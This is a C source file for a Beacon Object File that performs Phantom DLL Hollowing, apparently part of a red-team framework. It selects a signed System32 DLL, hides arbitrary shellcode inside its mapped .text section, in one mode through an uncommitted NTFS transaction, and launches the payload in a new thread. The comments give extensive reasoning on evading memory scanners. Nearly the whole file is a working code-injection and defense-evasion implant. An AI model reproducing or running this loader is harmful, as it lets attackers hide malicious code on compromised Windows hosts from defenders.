/* phantom.c — Phantom DLL Hollowing.
 *
 * WHAT PROBLEM THIS SOLVES. Every other way this framework puts code in memory
 * ends up in MEM_PRIVATE, +RX, backed by nothing — the reflective PE loader
 * says so in its own rest-gaps, and it is the one artifact that cannot be
 * hidden by changing permissions, because the VAD and the section control area
 * are immutable. Forrest Orr's measurement is the reason this file exists:
 * executable memory on a normal Windows host is almost exclusively MEM_IMAGE,
 * so MEM_PRIVATE +RX is a statistical outlier whatever else is done to it.
 *
 * THE TECHNIQUE, in one paragraph. Create a section with SEC_IMAGE from a file
 * handle to a legitimate, signed DLL that is NOT already loaded in this
 * process, map a view of it, and put the payload in the slack of its .text.
 * The result is a +RX region of type MEM_IMAGE whose backing file resolves to a
 * real Microsoft-signed DLL on disk. The file on disk is never modified.
 *
 * TWO MODES, AND THE DIFFERENCE IS THE WHOLE POINT:
 *
 *   map   Classic DLL hollowing. Open the DLL read-only, create the SEC_IMAGE
 *         section, map it, then NtProtect the .text page to RW, write, and
 *         protect it back. Needs no privilege and no writable file. It leaves
 *         TWO artifacts: a protection change on image memory after mapping, and
 *         — the one defenders actually query — a PRIVATE page inside a shared
 *         image mapping, because modifying a shared image page triggers
 *         copy-on-write. VMMap and Moneta both show that directly.
 *
 *   txf   Phantom. Open the DLL inside an NTFS transaction, write the payload
 *         into the FILE image (at PointerToRawData, not VirtualAddress — the
 *         file is not mapped yet, so sections sit at FileAlignment offsets),
 *         then create the SEC_IMAGE section from the TRANSACTED handle. The
 *         transaction is never committed, so the bytes never reach disk, and
 *         the mapped view arrives with the payload already in it: no
 *         NtProtect on image memory, and no private page. It costs a WRITE
 *         handle to the DLL, which System32 does not give an unprivileged user
 *         — so the operator copies a signed DLL somewhere writable first. The
 *         path is then less convincing to a human analyst, and still a
 *         genuinely Microsoft-signed file to a program.
 *
 * MODE probe WRITES AND MAPS NOTHING. It selects the host DLL and the implant
 * site and reports them. Run it first: it is the only mode whose output can be
 * checked against the host before anything is modified.
 *
 * THE SITE SELECTION IS IN phantom_select.h AND IT IS TESTED. Two things
 * silently corrupt a payload — base relocations applied at map time, and data
 * directories that live inside .text — and both are properties of the PE. That
 * logic is header-only and OS-independent so it runs natively in selftest.c
 * against real DLLs; see README.md for the measured results.
 *
 * Clean-room: technique from Forrest Orr's write-up and the structure of
 * daem0nc0re/TangledWinExec's PhantomDllHollower (BSD-3-Clause). No code from
 * either is reused — both are C++/C# with a CRT, this is a freestanding COFF
 * object whose only external symbols are the Beacon API and the imports the
 * loader resolves.
 *
 * AUTHORIZED RED-TEAM TOOLING. Rest-gaps + paired detection in README.md.
 */
#include "bofdefs.h"
#include "phantom_select.h"

/* ---- tiny helpers (no CRT in a BOF) -------------------------------------- */

static SIZE_T wlen(const WCHAR *s) { SIZE_T n = 0; while (s[n]) n++; return n; }

static void wcopy(WCHAR *dst, const WCHAR *src, SIZE_T cap)
{
    SIZE_T i = 0;
    for (; src[i] && i + 1 < cap; i++) dst[i] = src[i];
    dst[i] = 0;
}

static void wcat(WCHAR *dst, const WCHAR *src, SIZE_T cap)
{
    SIZE_T n = wlen(dst), i = 0;
    for (; src[i] && n + i + 1 < cap; i++) dst[n + i] = src[i];
    dst[n + i] = 0;
}

/* ASCII -> UTF-16, for an operator-supplied path. */
static void a2w(const char *a, int alen, WCHAR *w, SIZE_T cap)
{
    int i = 0;
    for (; i < alen && (SIZE_T)i + 1 < cap; i++) w[i] = (WCHAR)(u8)a[i];
    w[i] = 0;
}

/* UTF-16 -> ASCII, for printing a path back. Non-ASCII becomes '?' rather than
 * being dropped, so a mangled name is visibly mangled. */
static void w2a(const WCHAR *w, char *a, SIZE_T cap)
{
    SIZE_T i = 0;
    for (; w[i] && i + 1 < cap; i++) a[i] = (w[i] < 0x80) ? (char)w[i] : '?';
    a[i] = 0;
}

static void zero(void *p, SIZE_T n) { u8 *b = (u8 *)p; while (n--) *b++ = 0; }

static void memcopy(void *d, const void *s, SIZE_T n)
{
    u8 *dd = (u8 *)d; const u8 *ss = (const u8 *)s;
    while (n--) *dd++ = *ss++;
}

/* Case-insensitive ASCII suffix test on a wide string. */
static int wends_dll(const WCHAR *s)
{
    SIZE_T n = wlen(s);
    if (n < 4) return 0;
    WCHAR a = s[n - 4], b = s[n - 3], c = s[n - 2], d = s[n - 1];
    if (a != '.') return 0;
    if (b != 'd' && b != 'D') return 0;
    if (c != 'l' && c != 'L') return 0;
    if (d != 'l' && d != 'L') return 0;
    return 1;
}

/* ---- the candidate search ------------------------------------------------ */

#define MAXPATH 520

/* THE HOST DLL'S MACHINE TYPE MUST MATCH THIS PROCESS, and the first version
 * never checked.
 *
 * Measured on a Windows 11 ARM64 host with the BOF running under x64 emulation:
 * System32 is full of ARM64 DLLs, the search happily picked one, and
 *
 *   map  "succeeded" — it mapped a foreign-architecture image into an x64
 *        process. The payload still ran, because it is raw shellcode and the
 *        host image's own code is never executed, so nothing failed loudly. But
 *        an x64 process with an ARM64 image mapped into it is itself an
 *        anomaly, which defeats the entire point of hiding in a plausible
 *        mapping.
 *   txf  FAILED HARD with STATUS_CONFLICTING_ADDRESSES (0xC0000018): the
 *        transacted section could not be relocated away from its preferred base
 *        of 0x180000000, which the emulation layer occupies.
 *
 * So the architecture is checked, and a mismatch is reported rather than
 * silently producing a worse disguise. Compile-time, because the object is
 * built per-architecture. */
#if defined(__aarch64__)
#  define PHANTOM_SELF_MACHINE 0xAA64
#elif defined(__x86_64__)
#  define PHANTOM_SELF_MACHINE 0x8664
#elif defined(__i386__)
#  define PHANTOM_SELF_MACHINE 0x014C
#else
#  error "unknown target architecture for the host-DLL machine-type check"
#endif

typedef struct {
    WCHAR   path[MAXPATH];
    u8     *buf;
    u32     len;
    ps_site site;
} candidate;

static HANDLE g_heap;

/* read_pe has to hand back a handle as well as a buffer; a file-scope slot
 * keeps the signature readable, and the BOF is single-threaded by construction
 * (the COFF loader holds one execution slot — see pkg/bof/inflight.go). */
static HANDLE candidateHandleOut;

static PVOID halloc(SIZE_T n)
{
    if (!g_heap) g_heap = KERNEL32$GetProcessHeap();
    return KERNEL32$HeapAlloc(g_heap, 0x8 /* HEAP_ZERO_MEMORY */, n);
}
static void hfree(PVOID p) { if (p && g_heap) KERNEL32$HeapFree(g_heap, 0, p); }

/* read_pe slurps a file. The whole image is needed because the relocation
 * directory and the section table have to be walked before a site is known. */
static u8 *read_pe(WCHAR *path, u32 *out_len, int want_write, HANDLE txn)
{
    DWORD access = want_write ? (GENERIC_READ | GENERIC_WRITE) : GENERIC_READ;
    HANDLE h;

    if (txn) {
        /* The transacted open needs GENERIC_WRITE even though nothing we write
         * will ever reach disk — the transaction isolates the modification, it
         * does not remove the need for the right to make it. This is the one
         * real cost of the txf mode. */
        h = KERNEL32$CreateFileTransactedW(path, access, 0, 0, OPEN_EXISTING,
                                           FILE_ATTRIBUTE_NORMAL, 0, txn, 0, 0);
    } else {
        h = KERNEL32$CreateFileW(path, access, FILE_SHARE_READ, 0, OPEN_EXISTING,
                                 FILE_ATTRIBUTE_NORMAL, 0);
    }
    if (h == INVALID_HANDLE_VALUE) return 0;

    DWORD hi = 0;
    DWORD size = KERNEL32$GetFileSize(h, &hi);
    if (size == 0xFFFFFFFFUL || hi != 0 || size < 0x200) { KERNEL32$CloseHandle(h); return 0; }

    u8 *buf = (u8 *)halloc(size);
    if (!buf) { KERNEL32$CloseHandle(h); return 0; }
    DWORD got = 0;
    if (!KERNEL32$ReadFile(h, buf, size, &got, 0) || got != size) {
        hfree(buf); KERNEL32$CloseHandle(h); return 0;
    }
    *out_len = (u32)size;
    /* The caller needs the handle for the txf write and for NtCreateSection, so
     * it is returned through the out-parameter convention below rather than
     * closed here. */
    candidateHandleOut = h;
    return buf;
}

/* pick_host walks System32 for a DLL that is
 *   (a) not already loaded in THIS process — modifying a mapped-and-used module
 *       is how a hollower crashes its own host, and
 *   (b) big enough, with a relocation-free and directory-free window.
 * The first match wins: walking the whole directory to find the "best" one
 * reads every PE in System32, which is thousands of file opens and the loudest
 * thing this BOF could possibly do.
 */
static int use_host(WCHAR *path, u32 need, HANDLE txn, candidate *out)
{
    u32 len = 0;
    candidateHandleOut = 0;
    u8 *buf = read_pe(path, &len, txn ? 1 : 0, txn);
    if (!buf) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] could not open the host DLL for %s (error %u). A transacted open needs "
            "GENERIC_WRITE on the file, which System32 does not grant even to an "
            "administrator — copy a signed DLL somewhere you control first.",
            txn ? "transacted write" : "read", KERNEL32$GetLastError());
        return 0;
    }
    ps_site site;
    int rc = ps_select(buf, len, need, 16, &site);
    if (rc != PS_OK) {
        BeaconPrintf(CALLBACK_ERROR, "[-] the host DLL is unusable: %s", ps_strerror(rc));
        hfree(buf);
        if (candidateHandleOut) KERNEL32$CloseHandle(candidateHandleOut);
        candidateHandleOut = 0;
        return 0;
    }
    if (site.machine != PHANTOM_SELF_MACHINE) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] the host DLL is machine 0x%x but this process is 0x%x. A foreign-architecture "
            "image is a worse disguise than none (and txf fails outright with "
            "STATUS_CONFLICTING_ADDRESSES, because the section cannot be relocated off its "
            "preferred base). Pick a host DLL built for this architecture.",
            site.machine, PHANTOM_SELF_MACHINE);
        hfree(buf);
        if (candidateHandleOut) KERNEL32$CloseHandle(candidateHandleOut);
        candidateHandleOut = 0;
        return 0;
    }
    wcopy(out->path, path, MAXPATH);
    out->buf  = buf;
    out->len  = len;
    out->site = site;
    return 1;
}

static int pick_host(u32 need, HANDLE txn, candidate *out, char *why, SIZE_T whycap)
{
    WCHAR dir[MAXPATH], pattern[MAXPATH];
    WIN32_FIND_DATAW fd;
    u32 scanned = 0, skipped_loaded = 0, skipped_open = 0, skipped_small = 0;
    u32 skipped_nogap = 0, skipped_hdr = 0, skipped_arch = 0;
    DWORD first_open_err = 0;

    if (!KERNEL32$GetSystemDirectoryW(dir, MAXPATH - 8)) {
        w2a(L"", why, whycap);
        return 0;
    }
    wcopy(pattern, dir, MAXPATH);
    wcat(pattern, L"\\*.dll", MAXPATH);

    HANDLE find = KERNEL32$FindFirstFileW(pattern, &fd);
    if (find == INVALID_HANDLE_VALUE) return 0;

    int found = 0;
    do {
        if (!wends_dll(fd.cFileName)) continue;
        scanned++;
        /* Already mapped here? Leave it alone. */
        if (KERNEL32$GetModuleHandleW(fd.cFileName)) { skipped_loaded++; continue; }

        WCHAR full[MAXPATH];
        wcopy(full, dir, MAXPATH);
        wcat(full, L"\\", MAXPATH);
        wcat(full, fd.cFileName, MAXPATH);

        u32 len = 0;
        candidateHandleOut = 0;
        u8 *buf = read_pe(full, &len, txn ? 1 : 0, txn);
        if (!buf) {
            skipped_open++;
            if (!first_open_err) first_open_err = KERNEL32$GetLastError();
            continue;
        }

        ps_site site;
        int rc = ps_select(buf, len, need, 16, &site);
        if (rc != PS_OK) {
            if (rc == PS_ERR_TOO_SMALL)      skipped_small++;
            else if (rc == PS_ERR_NO_GAP)    skipped_nogap++;
            else                             skipped_hdr++;
            hfree(buf);
            if (candidateHandleOut) KERNEL32$CloseHandle(candidateHandleOut);
            candidateHandleOut = 0;
            continue;
        }
        if (site.machine != PHANTOM_SELF_MACHINE) {
            skipped_arch++;
            hfree(buf);
            if (candidateHandleOut) KERNEL32$CloseHandle(candidateHandleOut);
            candidateHandleOut = 0;
            continue;
        }
        wcopy(out->path, full, MAXPATH);
        out->buf  = buf;
        out->len  = len;
        out->site = site;
        found = 1;
        break;
    } while (KERNEL32$FindNextFileW(find, &fd));
    KERNEL32$FindClose(find);

    /* Each cause is reported SEPARATELY. The first version lumped
     * open-failures, size-failures and header-failures into one
     * "too small/unreadable" bucket, and on a real host 301 of 302 DLLs landed
     * in it — which made it impossible to tell from the output whether the scan
     * was being refused by sharing, by size, or by a parse. */
    /* SPLIT ACROSS TWO CALLS because the loader's BeaconPrintf takes at most
     * EIGHT variadic arguments and silently zeroes the rest — see bofdefs.h. */
    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] scanned %u DLL(s): %u already mapped | %u unopenable (first error %u) | "
        "%u .text too small for %u bytes",
        scanned, skipped_loaded, skipped_open, first_open_err, skipped_small, need);
    BeaconPrintf(CALLBACK_OUTPUT,
        "[*]   ... %u header rejected | %u no relocation-free window | "
        "%u wrong architecture (this process needs machine 0x%x)",
        skipped_hdr, skipped_nogap, skipped_arch, (u32)PHANTOM_SELF_MACHINE);
    (void)why; (void)whycap;
    return found;
}

/* ---- modes --------------------------------------------------------------- */

static void print_site(candidate *c)
{
    char p[MAXPATH];
    w2a(c->path, p, sizeof p);
    BeaconPrintf(CALLBACK_OUTPUT, "[+] host DLL  : %s", p);
    BeaconPrintf(CALLBACK_OUTPUT,
        "[+] .text     : rva 0x%x  raw 0x%x  vsize 0x%x  rawsize 0x%x",
        c->site.text_rva, c->site.text_raw, c->site.text_vsize, c->site.text_rawsize);
    BeaconPrintf(CALLBACK_OUTPUT,
        "[+] site      : delta 0x%x -> rva 0x%x / file 0x%x  (%u relocation "
        "target(s) inside .text, all avoided)",
        c->site.delta, c->site.rva, c->site.file_off, c->site.reloc_targets);
}

static void mode_probe(u32 need, WCHAR *host)
{
    candidate c;
    zero(&c, sizeof c);
    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] probe: selecting a host DLL for a %u-byte payload. Nothing is "
        "written, nothing is mapped.", need);
    if (host && host[0] ? !use_host(host, need, 0, &c) : !pick_host(need, 0, &c, 0, 0)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] no suitable host DLL in System32 for %u bytes. Either the payload is large, "
            "this process already has most of System32 mapped, or System32 holds no DLL of "
            "THIS process's architecture (an ARM64 host serving an x64 process is the common "
            "case) — try a smaller payload, or name a host DLL as the 4th argument.", need);
        return;
    }
    print_site(&c);
    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] probe only — no section was created. Run `map` or `txf` to implant.");
    if (candidateHandleOut) KERNEL32$CloseHandle(candidateHandleOut);
    hfree(c.buf);
}

/* map_section creates the SEC_IMAGE section from a file handle and maps it. */
static PVOID map_image(HANDLE hFile, SIZE_T *out_view)
{
    HANDLE sec = 0;
    /* PAGE_READONLY is IGNORED for SEC_IMAGE: every mapped image arrives as
     * PAGE_EXECUTE_WRITECOPY. It is passed because the parameter is not
     * optional, not because it has an effect. */
    NTSTATUS st = NTDLL$NtCreateSection(&sec, SECTION_ALL_ACCESS, 0, 0,
                                        PAGE_READONLY, SEC_IMAGE, hFile);
    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] NtCreateSection(SEC_IMAGE) failed: 0x%x. SEC_IMAGE VALIDATES the PE, so "
            "this is usually a malformed or unsupported image rather than a permission "
            "problem — 0xc0000005 in particular means the header did not pass.", st);
        return 0;
    }
    PVOID base = 0;
    SIZE_T view = 0;
    st = NTDLL$NtMapViewOfSection(sec, NtCurrentProcess(), &base, 0, 0, 0, &view,
                                  ViewShare, 0, PAGE_READONLY);
    NTDLL$NtClose(sec);
    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] NtMapViewOfSection failed: 0x%x", st);
        return 0;
    }
    *out_view = view;
    return base;
}

/* prove_region turns the central claim of this technique from an assertion into
 * a measurement.
 *
 * "MEM_IMAGE, backed by the host DLL" is the ONLY reason to do any of this —
 * every other route this framework has produces MEM_PRIVATE +RX, which on a
 * normal host is a statistical outlier. So the region is queried and the answer
 * is printed: a run that says MEM_IMAGE has proven it, and one that says
 * MEM_PRIVATE has proven the opposite and must not read as success. */
static void prove_region(PVOID at)
{
    MEMORY_BASIC_INFORMATION mbi;
    zero(&mbi, sizeof mbi);
    if (KERNEL32$VirtualQuery(at, &mbi, sizeof mbi) != sizeof mbi) {
        BeaconPrintf(CALLBACK_ERROR, "[-] VirtualQuery failed (%u) — the region type is "
                     "UNPROVEN, which is not the same as proven good",
                     KERNEL32$GetLastError());
        return;
    }
    const char *kind = "UNKNOWN";
    if (mbi.Type == MEM_IMAGE)        kind = "MEM_IMAGE";
    else if (mbi.Type == MEM_MAPPED)  kind = "MEM_MAPPED";
    else if (mbi.Type == MEM_PRIVATE) kind = "MEM_PRIVATE";

    BeaconPrintf(CALLBACK_OUTPUT,
        "[+] VirtualQuery @ %p: Type=%s (0x%x) Protect=0x%x AllocationBase=%p",
        at, kind, mbi.Type, mbi.Protect, mbi.AllocationBase);

    if (mbi.Type != MEM_IMAGE) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] the region is NOT MEM_IMAGE. That is the single property this technique "
            "exists to produce, so this run achieved nothing a plain VirtualAlloc would not.");
    }
}

static void run_payload(PVOID at)
{
    DWORD tid = 0;
    HANDLE th = KERNEL32$CreateThread(0, 0, at, 0, 0, &tid);
    if (!th) {
        BeaconPrintf(CALLBACK_ERROR, "[-] CreateThread failed: %u", KERNEL32$GetLastError());
        return;
    }
    KERNEL32$CloseHandle(th);
    BeaconPrintf(CALLBACK_OUTPUT,
        "[+] payload thread %u started at %p. The BOF returns NOW and does not wait: "
        "holding the loader's single execution slot for the lifetime of a payload is "
        "pitfall 14 (see pkg/bof/inflight.go).", tid, at);
}

static void mode_map(u8 *payload, u32 plen, int exec, WCHAR *host)
{
    candidate c;
    zero(&c, sizeof c);
    if (host && host[0] ? !use_host(host, plen, 0, &c) : !pick_host(plen, 0, &c, 0, 0)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] no suitable host DLL for %u bytes", plen);
        return;
    }
    HANDLE hFile = candidateHandleOut;
    candidateHandleOut = 0;
    print_site(&c);

    SIZE_T view = 0;
    PVOID base = map_image(hFile, &view);
    KERNEL32$CloseHandle(hFile);
    hfree(c.buf);
    if (!base) return;

    u8 *dst = (u8 *)base + c.site.rva;
    DWORD old = 0;
    if (!KERNEL32$VirtualProtect(dst, plen, PAGE_READWRITE, &old)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] VirtualProtect(RW) failed: %u",
                     KERNEL32$GetLastError());
        NTDLL$NtUnmapViewOfSection(NtCurrentProcess(), base);
        return;
    }
    memcopy(dst, payload, plen);
    if (!KERNEL32$VirtualProtect(dst, plen, old, &old)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] VirtualProtect(restore) failed: %u",
                     KERNEL32$GetLastError());
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[+] implanted %u bytes at %p — the host DLL on disk was NOT modified.", plen, dst);
    prove_region(dst);
    BeaconPrintf(CALLBACK_OUTPUT,
        "[!] mode `map` leaves TWO artifacts by construction: a protection change on "
        "IMAGE memory after mapping, and one PRIVATE page inside a shared image mapping "
        "(copy-on-write). VMMap and Moneta both query that directly. Use `txf` to avoid "
        "both, at the cost of needing a writable copy of the DLL.");

    if (exec) run_payload(dst);
}

static void mode_txf(u8 *payload, u32 plen, int exec, WCHAR *host)
{
    HANDLE txn = 0;
    NTSTATUS st = NTDLL$NtCreateTransaction(&txn, TRANSACTION_ALL_ACCESS, 0, 0, 0, 0, 0, 0, 0, 0);
    if (!NT_SUCCESS(st) || !txn) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] NtCreateTransaction failed: 0x%x. TxF is present on every NTFS volume but "
            "deprecated; if this fails the host may have it disabled, and `map` is the "
            "fallback.", st);
        return;
    }

    candidate c;
    zero(&c, sizeof c);
    if (host && host[0] ? !use_host(host, plen, txn, &c) : !pick_host(plen, txn, &c, 0, 0)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] no host DLL could be opened TRANSACTED for write. A transacted open needs "
            "GENERIC_WRITE on the file, which System32 does not grant even to an "
            "administrator (its files are owned by TrustedInstaller) — copy a signed DLL "
            "into a directory you control and pass its path as the 4th argument.");
        NTDLL$NtClose(txn);
        return;
    }
    HANDLE hFile = candidateHandleOut;
    candidateHandleOut = 0;
    print_site(&c);

    /* Write at the FILE offset, not the RVA: the image is not mapped yet, so
     * sections sit at FileAlignment offsets rather than SectionAlignment ones.
     * Using the RVA here is the classic error and it lands the payload in the
     * wrong section entirely. */
    memcopy(c.buf + c.site.file_off, payload, plen);

    if (KERNEL32$SetFilePointer(hFile, 0, 0, FILE_BEGIN) == 0xFFFFFFFFUL) {
        BeaconPrintf(CALLBACK_ERROR, "[-] SetFilePointer failed: %u", KERNEL32$GetLastError());
        goto done;
    }
    DWORD wrote = 0;
    if (!KERNEL32$WriteFile(hFile, c.buf, c.len, &wrote, 0) || wrote != c.len) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] transacted WriteFile failed: %u (wrote %u of %u)",
            KERNEL32$GetLastError(), wrote, c.len);
        goto done;
    }

    SIZE_T view = 0;
    PVOID base = map_image(hFile, &view);
    if (!base) goto done;

    u8 *at = (u8 *)base + c.site.rva;
    BeaconPrintf(CALLBACK_OUTPUT,
        "[+] phantom section mapped at %p, payload already resident at %p — no "
        "NtProtect on image memory and no private page, because the view was created "
        "from the transacted file.", base, at);
    BeaconPrintf(CALLBACK_OUTPUT,
        "[+] the transaction is never committed, so the %u modified bytes never reach "
        "disk: the file's on-disk hash and signature are unchanged.", plen);
    prove_region(at);

    if (exec) run_payload(at);

done:
    /* The transaction is deliberately ABANDONED rather than rolled back
     * explicitly: closing the handle discards it, and an explicit rollback adds
     * a call that buys nothing. The mapped view survives the transaction — the
     * section object holds its own reference to the file object. */
    if (hFile) KERNEL32$CloseHandle(hFile);
    NTDLL$NtClose(txn);
    hfree(c.buf);
}

/* ---- entry point --------------------------------------------------------- */

void go(char *args, int alen)
{
    datap parser;
    BeaconDataParse(&parser, args, alen);

    int mlen = 0;
    char *mode = BeaconDataExtract(&parser, &mlen);
    int plen = 0;
    char *payload = BeaconDataExtract(&parser, &plen);
    int exec = BeaconDataInt(&parser);
    int hlen = 0;
    char *hostA = BeaconDataExtract(&parser, &hlen);
    WCHAR host[MAXPATH];
    host[0] = 0;
    if (hostA && hlen > 1) a2w(hostA, hlen - 1, host, MAXPATH); /* drop the NUL */

    if (!mode || mlen <= 0) {
        BeaconPrintf(CALLBACK_ERROR,
            "usage: phantom <probe|map|txf> <payload> <exec 0|1> [host-dll-path]\n"
            "  probe  select a host DLL and an implant site; writes and maps NOTHING\n"
            "  map    classic DLL hollowing (no privilege needed; leaves a private "
            "page + an NtProtect on image memory)\n"
            "  txf    phantom hollowing via NTFS transaction (needs a WRITABLE copy of "
            "a signed DLL; leaves neither)\n"
            "  host-dll-path  optional: use THIS DLL instead of searching System32. Required "
            "in practice for txf, which needs GENERIC_WRITE on the file.");
        return;
    }

    u32 need = (plen > 0) ? (u32)plen : 1024u;

    if (mode[0] == 'p') {               /* probe */
        mode_probe(need, host);
        return;
    }
    if (!payload || plen <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "[-] modes map/txf need a payload");
        return;
    }
    if (mode[0] == 'm') {               /* map */
        mode_map((u8 *)payload, (u32)plen, exec, host);
        return;
    }
    if (mode[0] == 't') {               /* txf */
        mode_txf((u8 *)payload, (u32)plen, exec, host);
        return;
    }
    BeaconPrintf(CALLBACK_ERROR, "[-] unknown mode (expected probe, map or txf)");
}
